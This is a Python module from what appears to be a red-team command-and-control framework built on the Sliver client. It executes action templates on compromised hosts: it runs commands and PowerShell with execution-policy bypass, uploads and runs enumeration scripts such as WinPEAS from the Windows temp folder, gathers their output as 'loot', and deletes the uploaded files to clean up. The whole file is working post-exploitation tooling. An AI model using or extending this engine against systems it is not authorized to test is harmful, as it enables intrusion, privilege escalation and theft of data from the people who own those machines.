"""
Generic action execution engine.

Handles running action templates from the database:
- execute: direct command execution
- upload_execute: upload file then execute
- powershell: run via powershell.exe -EP Bypass
- python_module: call existing Python async function
"""

import asyncio
import importlib
import json
import logging
import os
from pathlib import Path

from .base import BaseOperation, save_loot_file
from ..core import sliver_client
from ..core.database import get_db
from ..core.config import SCRIPTS_DIR

logger = logging.getLogger(__name__)


def substitute_params(template: str, params: dict) -> str:
    """Replace {param.xxx} placeholders in command/arguments strings."""
    if not template or not params:
        return template
    result = template
    for key, value in params.items():
        result = result.replace(f"{{param.{key}}}", str(value))
    return result


async def run_action_batch(op_id: str, target_id: str, params: dict):
    """Execute a batch of actions against a target.

    params contains:
        action_ids: list of action template IDs to run
        target_type: "session" or "beacon"
        param_values: dict of {action_id: {param_name: value}}
        process_config: dict with global process spoofing settings
                        (process, process_args, ppid)
    """
    action_ids = params.get("action_ids", [])
    target_type = params.get("target_type", "session")
    param_values = params.get("param_values", {})
    process_config = params.get("process_config", {})

    op = BaseOperation(op_id, target_id, target_type)

    if not action_ids:
        op.log("No actions selected", level="warn")
        return

    # Check privilege level
    priv_level = _get_priv_level(target_id)

    # Load action templates from DB
    db = get_db()
    for action_id in action_ids:
        row = db.execute(
            "SELECT * FROM action_templates WHERE id = ?", (action_id,)
        ).fetchone()

        if not row:
            op.log(f"Action template '{action_id}' not found, skipping", level="warn")
            continue

        action = dict(row)

        # Check admin requirement
        if action["requires_admin"] and priv_level not in ("domain_admin", "local_admin"):
            op.log(
                f"Skipping '{action['name']}' (requires admin, current level: {priv_level or 'unknown'})",
                level="warn",
            )
            continue

        action_params = param_values.get(action_id, {})

        # Scope logs and loot to this action
        op.action_id = action_id
        op.log(f"Running: {action['name']}")

        try:
            if action["command_type"] == "python_module":
                await _run_python_module(op, target_id, target_type, action, action_params, process_config)
            else:
                await _run_generic_action(op, target_id, target_type, action, action_params)
        except asyncio.TimeoutError:
            op.log(f"'{action['name']}' timed out", level="error")
        except Exception as e:
            op.log(f"'{action['name']}' failed: {e}", level="error")

    op.log("All actions completed")


async def _run_python_module(op, target_id, target_type, action, action_params, process_config=None):
    """Dynamically import and call a Python operation module."""
    module_path = action["command"]  # e.g. "collection.collect_env_vars"
    parts = module_path.rsplit(".", 1)
    if len(parts) != 2:
        op.log(f"Invalid module path: {module_path}", level="error")
        return

    module_name, func_name = parts

    # Build params dict to pass to the function
    func_params = dict(action_params)
    func_params["_action_id"] = action["id"]

    # Inject global process spoofing settings (action-level params override)
    if process_config:
        for key, value in process_config.items():
            if key not in func_params or not func_params[key]:
                func_params[key] = value

    # For python modules, we call them with (op_id, session_id, params)
    # Import from src.operations.<module_name>
    try:
        mod = importlib.import_module(f".{module_name}", package=__package__)
        func = getattr(mod, func_name)
    except (ImportError, AttributeError) as e:
        op.log(f"Failed to load module {module_path}: {e}", level="error")
        return

    await func(op.op_id, target_id, func_params)


async def _run_generic_action(op, target_id, target_type, action, action_params):
    """Execute a generic action (execute, upload_execute, powershell)."""
    if target_type == "beacon":
        interact = await sliver_client.interact_beacon(target_id)
    else:
        interact = await sliver_client.interact_session(target_id)

    command_type = action["command_type"]
    command = substitute_params(action["command"], action_params)
    arguments = json.loads(action["arguments"]) if action["arguments"] else []
    arguments = [substitute_params(str(a), action_params) for a in arguments]

    if command_type == "execute":
        result = await _execute_cmd(op, interact, target_type, command, arguments)
        _process_output(op, action, result)

    elif command_type == "powershell":
        ps_cmd = command
        result = await _execute_cmd(
            op, interact, target_type,
            "powershell.exe",
            ["-ExecutionPolicy", "Bypass", "-Command", ps_cmd],
        )
        _process_output(op, action, result)

    elif command_type == "upload_execute":
        await _upload_and_execute(op, interact, target_type, action, action_params)


def _fmt_cmd(exe, args):
    """Format a command like Sliver console output."""
    parts = [exe] + [a for a in args] if args else [exe]
    return " ".join(parts)


async def _execute_cmd(op, interact, target_type, exe, args):
    """Execute a command and handle beacon futures."""
    op.log(f"[*] execute -- {_fmt_cmd(exe, args)}")
    result = await interact.execute(exe, args, output=True)
    if target_type == "beacon" and asyncio.isfuture(result):
        result = await asyncio.wait_for(result, timeout=300)
    return result


def _process_output(op, action, result):
    """Process command output and store as loot."""
    stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
    stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""

    if stdout:
        safe_name = action["id"].replace("-", "_") + "_output.txt"
        local = save_loot_file(op.op_id, op.session_id, safe_name, stdout.encode())
        op.store_loot(
            "enumeration",
            f"{action['name']} Output",
            file_path=local,
            description=action.get("description", ""),
            size_bytes=len(stdout),
        )
        op.log(f"Output collected ({len(stdout)} bytes)")
    else:
        op.log(f"No stdout output from {action['name']}", level="warn")

    if stderr:
        op.log(f"stderr: {stderr[:500]}", level="warn")


async def _upload_and_execute(op, interact, target_type, action, action_params):
    """Upload a file to the target and execute it."""
    local_path = Path(action["command"])

    # Try looking up via scripts DB by stem name (e.g. "winpeas" -> "WinPEAS")
    script_name = local_path.stem
    db_path = _resolve_script_path(script_name)
    if db_path and db_path.exists():
        local_path = db_path
    elif not local_path.is_absolute():
        # Fall back: resolve relative paths against SCRIPTS_DIR
        local_path = SCRIPTS_DIR.parent / action["command"]

    if not local_path.exists():
        op.log(f"File not found: {local_path} — set path in Settings > Scripts Directory", level="error")
        return

    arguments = json.loads(action["arguments"]) if action["arguments"] else []
    arguments = [substitute_params(str(a), action_params) for a in arguments]

    ext = local_path.suffix.lower()
    remote_temp = r"C:\Windows\Temp\ns_" + local_path.stem[:8] + ext

    op.log(f"[*] upload -- {local_path.name} -> {remote_temp}")
    with open(local_path, "rb") as f:
        upload_result = await interact.upload(remote_temp, f.read())
        if target_type == "beacon" and asyncio.isfuture(upload_result):
            await asyncio.wait_for(upload_result, timeout=300)

    try:
        if ext == ".ps1":
            # PowerShell script
            mode_flags = ""
            mode = action_params.get("mode", "")
            if mode:
                mode_map = {
                    "basic": "-Extended",
                    "extended": "-Extended",
                    "risky": "-Extended -Risky",
                    "audit": "-Extended -Audit",
                    "experimental": "-Extended -Risky -Audit -Experimental",
                }
                mode_flags = mode_map.get(mode, "")

            # Try to detect the invoke function name from the script
            invoke_name = local_path.stem.replace("_", "-")
            ps_cmd = f". {remote_temp}"
            if mode_flags:
                ps_cmd += f"; Invoke-{invoke_name} {mode_flags}"

            result = await _execute_cmd(
                op, interact, target_type,
                "powershell.exe",
                ["-ExecutionPolicy", "Bypass", "-Command", ps_cmd],
            )
        elif ext == ".sh":
            result = await _execute_cmd(op, interact, target_type, "/bin/sh", [remote_temp] + arguments)
        else:
            # Direct executable
            result = await _execute_cmd(op, interact, target_type, remote_temp, arguments)

        _process_output(op, action, result)
    finally:
        # Clean up
        try:
            op.log(f"[*] rm -- {remote_temp}")
            rm_result = await interact.rm(remote_temp)
            if target_type == "beacon" and asyncio.isfuture(rm_result):
                await asyncio.wait_for(rm_result, timeout=60)
        except Exception:
            op.log(f"Could not clean up {remote_temp}", level="debug")


def _resolve_script_path(stem: str):
    """Try to find a script in the DB by matching the file stem against script names.

    Does a case-insensitive match so 'winpeas' matches 'WinPEAS', etc.
    Returns a Path if found, None otherwise.
    """
    db = get_db()
    rows = db.execute("SELECT name, local_path FROM scripts").fetchall()
    for row in rows:
        if row["name"].lower() == stem.lower() and row["local_path"]:
            p = Path(row["local_path"])
            return p
    return None


def _get_priv_level(target_id: str) -> str:
    """Look up privilege level from DB."""
    db = get_db()
    for table in ("sessions", "beacons"):
        try:
            row = db.execute(f"SELECT priv_level FROM {table} WHERE id = ?", (target_id,)).fetchone()
            if row and row["priv_level"]:
                return row["priv_level"]
        except Exception:
            pass
    return ""
